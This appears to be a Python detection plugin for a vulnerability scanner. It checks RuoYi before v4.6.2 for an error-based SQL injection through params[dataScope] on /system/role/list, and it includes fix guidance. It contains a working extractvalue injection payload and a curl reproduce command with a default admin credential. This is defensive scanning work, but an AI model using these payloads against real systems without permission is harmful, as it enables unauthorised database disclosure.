# -*- coding: utf-8 -*-
"""角色列表数据权限参数报错注入（dataScope）（N/A）—— plugin_factory 模板草稿（未审核，不进入 plugins/）。

判定权在引擎：本插件只返回三态 ScanResult，模板不直接决定最终报告。
只读探测：登录后 POST 只读列表接口，对比基线响应与报错注入响应的差分特征。
"""

from __future__ import annotations

import json

from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult, UnknownReason
from config import settings
from core.http import join_url
from core.login_chain import isolated_auth_session
from core.lowpriv import resolve_surface_account
from lib.colors import no, ok
from lib.output import emit
from plugins.base import PluginBase

ERROR_MARKERS = (
    "XPATH syntax error",
    "Error querying database",
    "SQLSyntaxErrorException",
)


class RuoyiRoleDatascopeSqliPlugin(PluginBase):
    """角色列表数据权限参数报错注入（dataScope） 检测插件（plugin_factory 草稿）"""

    name = "角色列表数据权限参数报错注入（dataScope）"
    cve = "N/A"
    cve_published = ""
    source = "RuoYi 官方修复提交 e1cab589f2"
    severity = "high"
    category = "vuln"
    description = "RuoYi < v4.6.2 的只读列表接口 POST /system/role/list 将请求参数 params[dataScope] 拼接到 SQL，DataScopeAspect 未在切面前清空该参数，可报错注入泄露数据库名（无专属 CVE，官方修复提交 e1cab589f2「修复两处存在SQL注入漏洞问题」自 v4.6.2 起生效，同时修复本处与 CVE-2023-49371 的 ancestors 拼接）"
    fix = "升级到包含官方修复提交 e1cab589f2 的 RuoYi v4.6.2+（DataScopeAspect.doBefore 先 clearDataScope(point) 清空 params[dataScope]）"
    fix_detail = "【升级方案】升级 RuoYi 至 v4.6.2 及以上\n【代码修复】DataScopeAspect.doBefore 在执行 handleDataScope 前调用 clearDataScope(point)，将 BaseEntity.params['dataScope'] 置空后再拼接数据权限 SQL\n【配置加固】限制具备 system:role:list 权限的账号范围；数据库账号最小权限\n【WAF 规则】拦截 params[dataScope] 中含 extractvalue/updatexml/引号/括号 的请求\n【合规】OWASP A03:2021 注入；等保2.0 8.1.3 输入校验"
    reproduce = "# 1. 用具备 system:role:list 权限的账号登录（本机验证用 admin:admin123）\n# 2. 基线：POST /system/role/list，params[dataScope] 为空\n# 3. 注入：payload 含 extractvalue 报错表达式\ncurl -b c.txt -X POST 'http://target/system/role/list' -H 'Accept: application/json' -d 'params[dataScope]=and extractvalue(1,concat(0x7e,(select database()),0x7e))'\n# 预期（漏洞版）：响应含 XPATH syntax error / SQL 报错特征\n# 预期（修复版）：响应为正常角色列表 JSON"
    affected_versions = ">=3.0,<4.6.2"
    cvss_vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N"
    compliance = "等保2.0:8.1.3;OWASP:A03:2021"
    vuln_type = "sqli"
    requires_auth = False
    anonymous_probe = False
    path_scope = "api"
    supports_waf_bypass = False

    _ENDPOINT = "/system/role/list"
    _PARAM_NAME = "params[dataScope]"
    _PAYLOAD = "and extractvalue(1,concat(0x7e,(select database()),0x7e))"

    def verify(self, target, session):
        creds = resolve_surface_account(session)
        if not creds:
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                evidence="缺少探测账号，需 --surface-account user:pass 提供，无法验证注入",
                unknown_reason=UnknownReason.NO_LOWPRIV.value,
            )
        low_user, low_pass = creds
        with isolated_auth_session(
            target,
            low_user,
            low_pass,
            timeout=settings.RuoYiAuth.TIMEOUT,
            parent=session,
        ) as (isolated, ok_login, reason):
            if not ok_login:
                return ScanResult(
                    kind="info",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    evidence=f"探测账号 {low_user} 登录失败：{reason}",
                    unknown_reason=UnknownReason.AUTH_WALL.value,
                )
            url = join_url(target, self._ENDPOINT)
            headers = {
                "Accept": "application/json, text/javascript, */*; q=0.01",
                "X-Requested-With": "XMLHttpRequest",
                "Content-Type": "application/x-www-form-urlencoded",
            }
            try:
                control_resp = isolated.post(url, headers=headers, data={self._PARAM_NAME: ""})
                inject_resp = isolated.post(url, headers=headers, data={self._PARAM_NAME: self._PAYLOAD})
                control_text = control_resp.text or ""
                inject_text = inject_resp.text or ""
            except Exception as exc:
                emit(no(f"{self.name}（网络异常）"))
                return ScanResult(
                    kind="info",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    url=url,
                    evidence=f"请求异常: {exc}",
                    unknown_reason=UnknownReason.UNREACHABLE.value,
                )
            if "formLogin" in control_text or "请先登录" in control_text:
                return ScanResult(
                    kind="info",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    url=url,
                    evidence="列表接口返回登录页，会话未生效，无法判定",
                    unknown_reason=UnknownReason.AUTH_WALL.value,
                )
            control_hit = any(marker in control_text for marker in ERROR_MARKERS)
            inject_hit = any(marker in inject_text for marker in ERROR_MARKERS)
            if inject_hit and not control_hit:
                emit(ok(f"存在 {self.name}"))
                return ScanResult(
                    kind="vuln",
                    name=self.name,
                    severity=self.severity,
                    status=STATUS_CONFIRMED,
                    url=url,
                    evidence=f"探测账号 {low_user} 的 dataScope 报错注入响应出现 SQL 报错特征，基线响应未出现",
                    fix=self.fix,
                    extra={
                        "method": "POST",
                        "path": self._ENDPOINT,
                        "vuln_type": self.vuln_type,
                        "plugin_name": "ruoyi_role_datascope_sqli",
                    },
                )
            if self._is_normal_list(control_text) and self._is_normal_list(inject_text):
                emit(no(f"不存在 {self.name}"))
                return ScanResult(
                    kind="info",
                    name=self.name,
                    status=STATUS_SAFE,
                    url=url,
                    evidence=f"探测账号 {low_user} 注入请求返回正常列表 JSON，未出现 SQL 报错特征",
                    extra={
                        "method": "POST",
                        "path": self._ENDPOINT,
                        "negatives": ["no_sql_error_marker_in_inject_response"],
                    },
                )
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=url,
                evidence=f"注入响应缺少可判定特征（HTTP {inject_resp.status_code}），不予判定",
                unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
            )

    @staticmethod
    def _is_normal_list(text):
        try:
            payload = json.loads(text)
        except Exception:
            return False
        if not isinstance(payload, dict):
            return False
        return payload.get("code") in (0, 200) and ("rows" in payload or "total" in payload)
